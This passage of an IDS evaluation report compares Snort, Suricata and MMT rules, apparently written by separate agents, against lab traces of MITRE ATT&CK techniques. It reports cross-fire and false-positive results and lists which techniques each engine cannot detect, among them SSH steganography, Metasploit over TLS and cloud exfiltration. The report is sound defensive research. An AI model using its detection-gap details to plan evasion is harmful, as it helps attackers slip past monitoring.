- **T1001.002, steganography over scp; T1021.004, SSH session; T1599.001 SSH1/SSH2, iptables changes over SSH:**
  commands and files travel inside SSH. Banners, key exchange and sizes match the benign SSH traces (the stego and
  benign scp traces differ by under 0.2 kB).

**No rule in some engines:**
- **T1665, Metasploit behind a proxy:** no Suricata rule. The real marker is Metasploit's URI checksum, which Suricata
  cannot compute without Lua. Snort 1091530 approximates it (stager-shaped URI answered with `application/octet-stream`,
  weak); MMT 417 computes the checksum.
- **T1573.002, Metasploit over TLS:** no Snort rule (no SNI or certificate buffer in Snort 3.7.3). MMT 418 and
  Suricata 1092523 are heuristics: MMT 418 keys on no SNI plus a certificate without subjectAltName, Suricata 1092523 on
  no SNI plus OpenSSL's default subject `O=Internet Widgits Pty Ltd`.
- **T1537 and T1567.002, OneDrive and Google Drive:** no MMT rule. Snort and Suricata keep presence-only SNI rules,
  named as such.

## 3. Setup on the DGX

The engines, images and shims are batch 2's, unchanged (`examples/2026-12-05-attack-us26-batch2/evidence/arm64-repro/dgx-setup.md`):

| Engine | Image (arm64) | Version |
|---|---|---|
| Snort 3 | `snort-rule-generator/snort:3.7.3.0` | 3.7.3.0 |
| Suricata 7 | `jasonish/suricata:7.0.17@sha256:6f915ca6…` | 7.0.17 |
| MMT | `attack-us26-b2/mmt:1.2.20` | MMT-Security 1.2.20 (a78a4fd) with MMT-DPI 1.10.3 (6a0afb46) |
| cyberlab tools | `cyberlab/tools:local` | TShark 4.2.5, tcpdump 4.99.4 |

- **cyberlab:** the checkout at `123cef8` (2026-12-05). `git fetch` on 2026-12-06 showed main has not moved. Its
  `SKILL.md` says version 1.8.0; `git describe` prints `v1.5.0-25-g123cef8` because later releases are not tagged in
  that clone. The commit is the reference.
- **Repo clone on the DGX:** `~/workspace/montimage-projects/srg-attack-us26-b3`, a clone of this branch at `d6b1d86`
  (PR #130's head), with the batch-3 bundle synced from the Mac before each evaluation. `~/experiments/attack-us26-b3/bin/env.sh`
  is batch 2's `env.sh` with `SRG` pointed at this clone.
- **Labs first, then writers.** Four lab builders (one per group) built the labs and checked every marker with tshark,
  recording frame numbers (`lab/shared/G*/README.md`). Writers started a group as soon as its labs were done. Each lab
  uses its own TEST-NET /27 on an internal Docker bridge with no egress, and digest-pinned base images. Every trace passed
  `cyberlab verify` and the `rule-test` capture profiles (checksum-bad, pcapng); the only exception is `nmap-sweep`,
  which is ARP only and has no checksum to rewrite.
- **Default benign set:** the 8 `benign-noise` scenarios captured once in batch 2
  (`~/experiments/attack-us26-b2/refresh/traces/benign-noise/`). Every writer passed all 8 as `--benign` to every rule.
- MMT ran only inside its container. Nothing was built or run on macOS.

## 4. Rules per capture next to the paper's Table 4

The paper columns are the technique's Table 4 cells: ● every pcap detected, ○ none, k/n partly. Rule ids in the Snort and
Suricata columns are alerting sids only; flowbits helpers are left out. "—" means no rule. "Lab attack trace" is the
evidence the rules were tested on: **real** (the real open-source tool) or **reimplementation** (the tool's documented wire behaviour from its pinned
source; for T1105 a real FTP client against a reimplemented Metasploit FTP server). The detection columns (detected per engine, Type-P flow recall) **cannot be filled until the captures are
published**, so they are left out rather than shown empty.

| Capture | Tactic | RS1 | RS2 | RS3 | RS4 | RS5 | RS6 | Lab attack trace | MMT | Snort 3 | Suricata 7 |
|---|---|---|---|---|---|---|---|---|---|---|---|
| T1039-Data_from_Network_Shared_Drive-SMB | Collection | ● | ○ | ● | ● | ● | ● | real | 380 | 1091401 | 1092401 |
| T1087.002-Account_Discovery-HTTP | Discovery | ● | ● | ● | ● | ● | ● | reimplementation | 381 | 1091405 | 1092402, 1092403 |
| T1112-Modify_Registry-WINREG | Defense Evasion | ● | ○ | ● | ● | ● | ● | real | 382 | 1091410 | 1092404 |
| T1207-Rogue_Domain_Controller-DCERPC | Defense Evasion | ● | ○ | ● | ● | ● | ● | reimplementation | 383 | 1091415 | 1092405 |
| T1615-Group_Policy_Discovery-TCP | Discovery | ● | ○ | ● | ● | ● | ● | reimplementation | 384 | 1091420 | 1092407 |
| T1534-Internal_Spear-phishing-SMTP | Lateral Movement | ● | ○ | ● | ● | ● | ● | real | 395 | 1091450 | 1092450 |
| T1566.001-Phishing-SMTP | Initial Access | ● | 1/2 | ● | ● | ● | ● | real | 396 | 1091455 | 1092455 |
| T1566.002-Phishing | Initial Access | ● | 1/2 | ● | ● | ● | ● | reimplementation | 397 | 1091460 | 1092460 |
| T1589.002-Gather_Victim_Identity_Information-SMTP | Reconnaissance | ● | ○ | ● | ● | ● | ● | reimplementation | 398 | 1091465 | 1092465 |
| T1667-Email_Bombing-TCP | Impact | ● | ○ | ● | ● | ● | ● | real | 399 | 1091470 | 1092470 |
| T1189-Drive-by_Compromise-HTTP1 | Initial Access | 1/2 | 1/2 | ● | ● | ● | ● | reimplementation | 400 | 1091475 | 1092475, 1092476 |
| T1189-Drive-by_Compromise-HTTP2 | Initial Access | 1/2 | 1/2 | ● | ● | ● | ● | reimplementation | 401 | 1091480 | 1092480 |
| T1505.003-Server_Software_Component-HTTP | Persistence | ● | ○ | ● | ● | ● | ● | reimplementation | 402 | 1091485 | 1092485, 1092486, 1092487 |
| T1041-Exfiltration_Over_C2_Channel-HTTP | Exfiltration | ○ | ● | ● | ● | ● | ● | reimplementation | 415 | 1091520, 1091521 | 1092520 |
| T1104-Multi-Stage_Channels | Command and Control | ○ | ● | ● | ● | ● | ● | reimplementation | 416 | 1091525, 1091526 | 1092521 |
| T1665-Hide_Infrastructure-HTTP | Command and Control | ● | ○ | ● | ● | ● | ● | reimplementation | 417 | 1091530 | — |
| T1573.002-Encrypted_Channel-SSL | Command and Control | ● | ○ | ● | ● | ● | ● | reimplementation | 418 | — | 1092523 |
| T1001.003-Data_Obfuscation-TLS | Command and Control | ● | ○ | ● | ● | ● | ● | reimplementation | 419 | 1091540 | 1092524 |
| T1496-Resource_Hijacking | Impact | ● | ○ | ● | ● | ● | ● | reimplementation | 420 | 1091545, 1091546 | 1092525 |
| T1218.010-System_Binary_Proxy_Execution-TLS | Defense Evasion | ● | ○ | ● | ● | ● | ● | reimplementation | 421 | 1091550 | 1092526 |
| T1537-Transfer_Data_to_Cloud_Account-TCP | Exfiltration | ● | ○ | ● | ● | ● | ● | reimplementation | — | 1091555 | 1092527 |
| T1567.002-Exfiltration_over_Web_Service-TCP | Exfiltration | ● | ○ | ● | ● | ● | ● | reimplementation | — | 1091560 | 1092528 |
| T1585.001-Establish_Accounts-TCP | Resource Development | ● | ○ | ● | ● | ● | ● | reimplementation | — | — | — |
| T1018-Remote_System_Discovery-TCP | Discovery | ○ | ● | ● | ● | ● | ● | real | 433, 434 | 1091590 | 1092590 |
| T1602.001-Data_from_Configuration_Repository-SNMP | Collection | ○ | ● | ● | ● | ● | ● | reimplementation | 435 | 1091595 | 1092591 |
| T1011-Exfiltration_Over_Other_Network_Medium-TCP | Exfiltration | ● | ○ | ● | ● | ● | ● | real | 436 | 1091600 | 1092592 |
| T1542.005-Pre-OS_Boot-TFTP | Persistence | ● | ● | ● | ● | ● | ● | real | 437 | 1091605 | 1092593 |
| T1105-Ingress_Tool_Transfer-FTP | Command and Control | ● | ● | ● | ● | ● | ● | reimplementation | 438 | 1091610 | 1092594 |
| T1570-Lateral_Tool_Transfer-FTP | Lateral Movement | ● | ● | ● | ● | ● | ● | real | 439 | 1091615 | 1092595 |
| T1568.001-Dynamic_Resolution-DNS | Command and Control | ● | ● | ● | ● | ● | ● | real | 440 | 1091620 | 1092596 |
| T1001.002-Data_Obfuscation-SSH | Command and Control | ● | ○ | ● | ● | ● | ● | real | — | — | — |
| T1021.004-Remote_Services-SSH | Lateral Movement | ● | ○ | ● | ● | ● | ● | real | — | — | — |
| T1200-Hardware_Additions-SSH | Initial Access | ● | ○ | ● | ● | ● | ● | real | 441 | 1091625 | 1092597 |
| T1599.001-Network_Boundary_Bridging-SSH1 | Defense Evasion | ● | ○ | ● | ● | ● | ● | real | — | — | — |
| T1599.001-Network_Boundary_Bridging-SSH2 | Defense Evasion | ● | ○ | ● | ● | ● | ● | real | — | — | — |

Evidence strength over the 30 captures with rules: 11 tested on real-tool traffic, 19 on reimplementations, none on
crafted traces. Some writers added crafted edge cases on top (listed in `rulegen/*.md`), labelled as such.

### 4.1 Lab trace correction: FakeTLS (T1001.003)

The MMT G3 writer compared the lab's FakeTLS trace with the tool's source and found that the first reimplementation
sent an all-zero ServerHello random, session id and key_share. raykaryshyn/FakeTLS `server.go` at a8895ce fills them
with `math/rand` bytes (lines 59–66). The Suricata writer had keyed rule 1092524 on those zeros. The trace was rebuilt
twice:

| Version | sha256 | Change |
|---|---|---|
| v1 | `aa1458ef9222…` | all-zero server fields (wrong) |
| v2 | `082c3853bb55…` | server fields and fixed-length records random-filled as in `server.go` |
| v3 (committed) | `b88e47d059ed…` | ClientHello byte-faithful to `client.c`: its 103-byte template, its SNI list, and glibc `rand()` reseeded with `srand(time(0))` where `client.c` calls it (checked byte-identical to the DGX libc) |

Suricata 1092524 was rewritten (rev 2) from `client.c`: the reseeding makes the key_share repeat bytes of the client
random and session id. It gives 0 alerts on v2 and 2 on v3. MMT 419 and Snort 1091540 never used the zero bytes and
pass unchanged on all three versions. The whole evaluation was re-run after the fix (section 5). This is the same
lesson as batch 2's two revisions: a reimplementation must be checked against the tool's source, not against the
reimplementer's memory.

## 5. Combined load and cross-fire (`evidence/crossfire/`)

**Combined load** (`crossfire/load/`).
- **Snort 3:** all 38 rules (32 alerting, 6 helpers) load in one configuration, with no duplicate sid. The lint warns
  that 1091555 and 1091560 use `ssl` options without `service ssl`, and that 1091485, 1091590, 1091600, 1091601 and
  1091615 have no fast pattern.
- **Suricata:** all 37 rules (33 alerting, 4 helpers) load, none fails.
- **MMT:** all 29 XML rules compile with `-Werror` and no warning, and one `mmt_sec_standalone` run loads them all.

**Cross-fire.** Each full ruleset ran on 400 lab traces with checksums off: 79 from batch 3 (the 57 shared lab traces
and 22 traces the writers added), 264 from batch 2 and 57 from the pilot labs. That is 1,200 replays, all rc=0
(`crossfire_long.tsv`, `hits.csv`; `hits.csv` classes each hit as same capture, other technique, benign trace or
other batch). **Every one of the 94 alerting rules fires on its own capture's lab trace.**

Hits on batch-3 benign traces, all of them on look-alikes the writers built to probe a threshold or a heuristic:
- **Snort 1091401 (T1039 bulk SMB read)** on the two 3-file benign copies (`lab/mmt/G1/pcap/smb-files-benign.pcap`,
  `lab/suricata/G1/smb-get3.pcap`). Its writer documented that Snort counts each match twice, so `count 4` fires on
  the third file; MMT 380 and Suricata 1092401 stay silent below 4 files.
- **Snort 1091420 and Suricata 1092407 (T1615 GPO search)** on base-scope GPO reads (`lab/mmt/G1/pcap/gpo-base-benign.pcap`),
  which MMT 384 excludes.
- **MMT 395 (T1534 mail with a link to a bare IP)** on both the Snort and the Suricata writers' SMTP look-alikes, and
  **Suricata 1092450** on the Snort writer's; both carry an internal login link. Snort 1091450 stays silent on both.

Expected overlaps between batch-3 techniques: the Caldera beacon rules fire on both Caldera traces (G1's T1087.002 and
G3's T1041 carry the same Sandcat channel); the executable-download rules (401, 1091480, 1092480) fire on the T1566.002
payload download; the FTP RETR and STOR rules fire on each other's download traces.

On batch-2 and pilot traces:
- The nmap SYN-probe rules (MMT 433, Snort 1091590, Suricata 1092590) fire on all four pilot port-scan traces (T1046):
  the same tool.
- The executable-download rules fire on batch-2's wget traces (T1204.001): MMT 401 on one attack trace, Snort 1091480
  and Suricata 1092480 on three attack traces **and on two benign traces**, which also download an executable. These
  are policy rules (any Windows executable over plain HTTP); their writers said so.
- The web-shell rules MMT 402, Snort 1091485 and Suricata 1092486 fire on the pilot's Ares C2 trace, and Suricata
  1092487 on its DVWA command-injection trace; both send OS commands in an HTTP parameter.
- **Snort 1091530 (T1665)** fires on batch-2's Hydra traces (attack 5, benign 1) and on the pilot's LOIC benign trace
  (3). The four-character stager-URI heuristic matches ordinary short URIs answered with `application/octet-stream`;
  a genuine weakness. On Metasploit-shaped URIs it fires on the lab trace and on one of the MMT G3 writer's two crafted
  source-length URIs (`msf_long_uri`), not on the other (`msf_uri_edge`); MMT 417, which computes the checksum, fires on
  all three.
- MMT 434 (ARP sweep) fires once on batch-2's DHCPig trace, and the double-extension rules (397, 1091460, 1092460) on
  batch-2's wget malicious-link trace.

As in batch 2, the rules are left as written: changing them now, after seeing other labs' traces, would be tuning.

**First evaluation run.** A first run (2026-12-06 10:30, `~/experiments/attack-us26-b3/eval-run1` on the DGX)
used Suricata 1092524 rev 1 and the v1 FakeTLS trace, and missed the writers' traces under `out/` folders (72 batch-3
traces). After the FakeTLS fix (section 4.1) the whole evaluation was run again (10:52); every number here is from that
second run. Between the runs only 1092524, the FakeTLS trace and the cross-fire trace list changed; the MMT
false-positive counts are identical, Snort's differ by 2 flows (1091480, 67 and 65) and Suricata's by 157 (1092596,
100,034 and 100,191 FP flows in total): run-to-run variance. 1092524 gave 0 in both runs.

## 6. False positives on the CSE-CIC-IDS2018 benign subset (`evidence/fp/`)

The subset and its manifests are the pilot's (`examples/2026-12-02-attack-us26/evidence/fp-subset/`): Wednesday
2018-02-14, 204 hosts, 204 captures, 4,259,831 one-way flows (2,230,228 two-way). Every alert counts as a false positive.
FPR is per one-way flow, with the two-way figure alongside. All 612 replays exited 0, and the rule hashes were checked
again at the end of the run (`fp/rules.sha256`, `fp/fp_run.log`).

| Ruleset | FP flows | FPR (one-way) | FPR (two-way) | Raw alerts | Distinct sids | Captures with alerts |
|---|---:|---:|---:|---:|---:|---:|
| MMT (batch 3) | 441,160 | 0.1036 | 0.1978 | 452,054 | 4 | 204 |
| Snort 3 (batch 3) | 165,525 | 0.0389 | 0.0742 | 191,876 | 3 | 204 |
| Suricata 7 (batch 3) | 100,191 | 0.0235 | 0.0449 | 115,368 | 3 | 198 |
| Batch 2 MMT / Snort 3 / Suricata 7 | 71 / 711 / 39,522 | 0.0000167 / 0.000167 / 0.00928 | | | | |
| ET Open default / max, Snort 2 (pilot) | | 0.135 / 0.376 | | | | |

Only ten rules fire at all (`fp/per_sid.csv`):

| Rule | Technique | FP flows | Captures | Reading |
|---|---|---:|---:|---|
| MMT 418 | T1573.002 | 430,746 | 204 | TLS ClientHello without SNI answered by a leaf certificate without subjectAltName. Every alert is an Internet host connecting to TCP 3389 on a capture host (`fpchar3.py`): RDP over TLS, whose clients send no SNI and whose servers present self-signed certificates without subjectAltName. Its writer predicted RDP over TLS as the main look-alike. |
| Snort 1091620 | T1568.001 | 165,406 | 204 | 4+ consecutive A records with TTL ≤ 180 s. Every alert is between private hosts: the internal resolver relaying CDN and load-balancer answers. |
| Suricata 1092596 | T1568.001 | 99,972 | 198 | 5+ short-TTL A records, repeated: same reading. |
| MMT 440 | T1568.001 | 10,179 | 189 | 10 distinct low-TTL addresses per name within 300 s: same reading, fewer flows because the window and distinct count are stricter. |
| Suricata 1092480, MMT 401, Snort 1091480 | T1189 | 165, 155, 65 | 73, 73, 40 | Windows executable in a plain-HTTP response: policy rules; these are real downloads. |
| MMT 433 | T1018 | 80 | 60 | nmap-style SYN (window 1024, MSS only), none between private hosts: plausibly real Internet scanning inside the benign capture. |
| Snort 1091560, Suricata 1092528 | T1567.002 | 54, 54 | 31, 31 | Presence-only SNI `www.googleapis.com`: real Google API use, as their writers predicted. |

Without the fast-flux rules and MMT 418 the three rulesets would flag 235 (MMT), 119 (Snort) and 219 (Suricata) flows,
FPR 0.000055, 0.000028 and 0.000051, the batch-2 order of magnitude. These rules passed every lab gate: 0 alerts on
50–120 benign lab traces each. The lab benign set has no CDN-style DNS answers and no RDP-over-TLS session (the cyberlab `rdp`
scenario did not trigger 418), so it could not show their base rate (section 8). Two writers flagged exactly this gap in their reports (MMT G4 for rule 440,
MMT G3 for rule 418).

**MMT message size.** With `input.max_message_size 32824` MMT dropped 102,759 oversized reports on the subset. A re-run
with 262144 dropped none and gave identical FP counts (`fp/mmt_msgsize262144_*.csv`), so the MMT figures are not lower
bounds.

**FTTAR and GM** are left empty in `fp/summary.csv`: there are no batch-3 true positives until the captures exist.

## 7. The six available pcaps (`evidence/pilot-pcaps/`)

The 6 published pcaps belong to pilot techniques (T1046, T1190, T1203, T1210 HTTP, T1498.001 HTTP and TCP). The batch-3
rules were replayed on them with the pilot harness as a cross-capture check: **no batch-3 rule in any engine fires on
any of the 6** (`pilot-pcaps/detection.csv`). Even the nmap SYN-probe rules stay silent on the T1046 capture, which
holds a single Type-P flow.

## 8. Findings for the skills and the harness

- **Labs built centrally, before the writers, worked.** No writer refused or stalled on lab building (batch 2's main
  problem). Each writer finished in 16–43 minutes and spent its time on signals, and all three engines were tested on
  the same packets.
- **Reimplementations need a check against the source.** Batch 2's two revisions came from recalled constants; batch 3's
  came from a reimplementer's shortcut (the FakeTLS zeros, section 4.1). The MMT G3 writer found three more places where
  a lab trace and the tool source disagree and followed the source: the Metasploit stager URI length (the lab sent 4
  characters, the source uses at least 5), Sandcat's default User-Agent (the lab sent Go-http-client, the source
  hard-codes a Chrome 60 string) and the Metasploit certificate names. Recommendation for cyberlab: a reimplementation
  lab's `expect.json` should assert each documented constant against the cited source line, not against the
  generator's own output.
- **Lab gates cannot show a rule's base rate.** The fast-flux and no-SNI heuristics passed every lab gate and then
  flagged 0.2–10% of enterprise flows. Recommendation for cyberlab's `benign-noise`: add a CDN-style DNS scenario
  (several A records with short TTLs) and an SNI-less TLS scenario (RDP over TLS, IP-addressed appliances), and have
  the skills require them for DNS and TLS heuristics.
- **Checksums.** Lab captures carry offloaded TCP checksums; every Snort and Suricata replay needs `-k none` (the
  `snort.sh` and `suricata.sh` default here). Several writers measured 0 alerts in the default mode.
- **DPI gaps (MMT).** MMT-DPI 1.10.3 has no fields for SMTP commands, the HTTP response body, SNMP PDUs, TFTP requests,
  DNS answer records, the SSH banner, SMB2, DCE/RPC, LDAP or TLS certificates, so 22 of the 29 MMT rules parse raw
  payload. The field requests are in `lab/mmt/G2/` and `lab/mmt/G4/dpi-requests.md`; none is filed.
- **Engine parser limits.** Snort 3.7.3.0's `dce_iface`/`dce_opnum` did not match the authenticated WINREG and DRSUAPI
  sessions, and Suricata 7.0.17 dropped DCE/RPC requests after NTLM authentication. Both writers matched the raw
  DCE/RPC header with a flowbits helper for the bind. Suricata cannot mix the request URI and the response body in one
  rule (helper 1092408), and stops raw inspection after the TLS handshake (section 4.1).
- **test_rule.sh tests one alerting rule per file**, so writers split multi-rule capture files into per-sid copies for
  the gate and re-checked the combined file.
- **Shared-host hygiene.** The MMT shim labels its containers `attack-us26-b2=mmt`, and the Snort and Suricata wrappers
  take no label, so writer containers could not all carry the batch label. One writer briefly ran 19 short tshark
  containers at once (cap 3). Images kept on the DGX for reproduction: `cyberlab-attack-us26-b3-g2-*` (G2 labs) and the
  Snort G2 writer's 4 lab images; everything else was removed.

## 9. Fairness

- **What the writers got.** Each writer got only the technique ids and the metadata line of each capture (attack,
  protocol, tool). The paper's Table 4 cells (`rs`) were stripped from what writers and lab builders received; only the
  orchestrator used them, for the selection.
- **What they tested on.** The batch-3 lab traces, batch 2's real-protocol traces and default benign set, and small
  extra traces they generated themselves. No writer tested on dataset or CSE-CIC-IDS2018 traffic.
- **What they could not reach.** `~/datasets/attack-us26` and `~/datasets/cic-ids2018-benign` were `chmod 000` from
  2026-12-06 09:10 to 10:29 (CET), while the lab builders and the twelve writers did their main work, and restored to 700
  for the evaluation (the uid-998 ACLs on the 6 pcaps survived). The FakeTLS rework (section 4.1: the G3 lab builder and
  the three G3 writers, 10:32–10:52) ran after the unlock; none of them was given the dataset paths. The lock only keeps out other uids; blindness also rests on writers not being given the
  paths.
- **Incidents** (each is recorded in the writer's report):
  - Snort G1 copied Snort G2's rule files into its DGX work dir with a glob; it never opened or loaded them and deleted
    them.
  - Snort G4 opened one other writer's rule file (1091401) to check the header format; nothing from it was used.
  - Suricata G4 picked up the 8 G3 Suricata rule files with a glob; they were loaded in its first cross-check run but not
    opened, then deleted, and the cross-check was re-run clean.
  - Suricata G1 tried to read the shared `rules-suricata/` folder; the permission system denied it.
  - Several writers listed the names of shared or other writers' folders without opening them (each report says which).
  - Suricata G1 and MMT G3 looked at the other group's Caldera lab trace (a lab trace, allowed as a negative) and then
    checked the Sandcat source before changing a rule.
- **Rules changed after evaluation.** Only Suricata 1092524, after the first run, because of the FakeTLS lab bug; the
  change came from the tool's source, not from the false-positive results (the rule gave 0 false positives in both runs).
  The rule files in the bundle differ from the evaluated replay file only by a comment line in 1092524 (its `Lab:` note,
  updated to the v3 trace).
- **No tuning on the benign subset.** The fast-flux and no-SNI rules stay as written although their FPR is now known.
  Changed versions must be scored as a new run.

## 10. Acceptance criteria (issue #91)

| Criterion | Status | Evidence |
|---|---|---|
| Bundle with report, rules per technique (MMT, Snort 3, Suricata 7), evidence, reproduction; no dataset pcaps or flow CSVs | pass | this bundle; lab pcaps are lab traffic only (< 1 MB each, SHA256SUMS); third-party tool sources not vendored (upstream URL and commit recorded in `lab/shared/G*/README.md`) |
| ≥ 20 techniques evaluated, choice explained, no-signal techniques listed | partial | 31 techniques / 35 captures selected and rules written (section 2); **scoring blocked**: none of the 35 captures is in the published archive |
| Per-technique table: detected per engine and Type-P recall next to Table 4 | partial | section 4 has rules per capture next to Table 4; detection and recall columns need the captures |
| ET Open default/max re-run reproduces the paper (or differences explained) | pass for the 6 published pcaps | pilot `table4_compare.csv`, reproduced on arm64 in batch 2 |
| FPR and FTTAR on a documented CSE-CIC-IDS2018 benign subset, GM/FTTAR definitions | partial | FPR per engine and per sid (section 6); FTTAR and GM need TPs from the missing captures |
| Rules not developed on the dataset pcaps (stated) | pass | section 9, `rulegen/*.md` |
| Dataset and paper cited as the license requires | pass | Citation section |
| `examples/README.md` lists the run | pass | Runs row |

## Reproduction

Every step runs on a Linux host with Docker (DGX: arm64).

1. **Engines and wrappers:** batch 2's `evidence/arm64-repro/dgx-setup.md`; `evidence/scripts/env-b3.sh` points the
   pilot harness at this bundle.
2. **Labs:** `lab/shared/G1..G4/` hold each lab's cyberlab definition (mission, expect.json, compose, generators) and
   its traces with SHA256SUMS. `cyberlab run <lab> <mode>` regenerates a trace; reimplementations rebuild from the
   cited upstream commits.
3. **Lab tests per writer:** the commands in `rulegen/<engine>-<group>.md`; writer-added traces are under
   `lab/<engine>/<group>/`.
4. **Cross-fire, FP subset, 6-pcap replay, MMT sensitivity:** `bash evidence/scripts/eval3.sh` on the DGX (phases
   replay, compile, load, crossfire, ds, fp, sens), then `evidence/scripts/collect3.sh`. See `evidence/scripts/README.md`.
5. **Scoring once the captures exist:** place them under `$ATT_DATA/pcaps/`, then run the pilot's `prep.sh`,
   `run_all.sh` (rulesets `snort suricata mmt`) and `score_all.sh` with `ATT_BUNDLE` set to this bundle, and fill
   section 4's detection and recall columns and section 6's FTTAR and GM (`fp_score.py --detection`).

## What is committed and what is not (CC BY-NC-ND 4.0)

**Committed:**
- the rules, writer notes, lab definitions and lab pcaps (lab traffic only, all under 1 MB);
- `evidence/selection.tsv` and `evidence/batch4-remaining.tsv` (dataset metadata text and the paper's cells, no
  addresses);
- aggregate CSVs: per-sid FP counts, summaries, the cross-fire long table and `hits.csv`, the 6-pcap per-run counts;
- rule hashes, lint and compile logs, and the evaluation scripts.

The batch is not in the site catalog yet: `landing-page/scripts/build-catalog.mjs` lists it in `NOT_IN_CATALOG` until
it is scored.

**Not committed, kept on the DGX:**
- dataset pcaps and flow CSVs;
- CSE-CIC-IDS2018 pcaps, alert tables and engine logs;
- anything carrying a dataset or CIC address;
- third-party tool sources.

## Citation

- Dataset: F. J. Muñoz Calle, R. M. Estepa Alonso, A. Estepa Alonso, J. E. Díaz Verdejo, *Dataset of MITRE ATT&CK
  Enterprise network attack PCAPNG*, idUS, Universidad de Sevilla, 2026. https://doi.org/10.12795/11441/188391, CC BY-NC-ND 4.0.
  Used for non-commercial research. No part of the dataset is redistributed.
- Paper: J. Muñoz-Calle, R. Estepa, A. Estepa, J. E. Díaz-Verdejo, "Detection capability and operational usability of
  network IDS Snort: A study based on MITRE ATT&CK framework", *Computers & Security* 172 (2027) 105189.
  https://www.sciencedirect.com/science/article/pii/S0167404826003652
- Benign traffic: CSE-CIC-IDS2018, Canadian Institute for Cybersecurity and Communications Security Establishment,
  https://www.unb.ca/cic/datasets/ids-2018.html
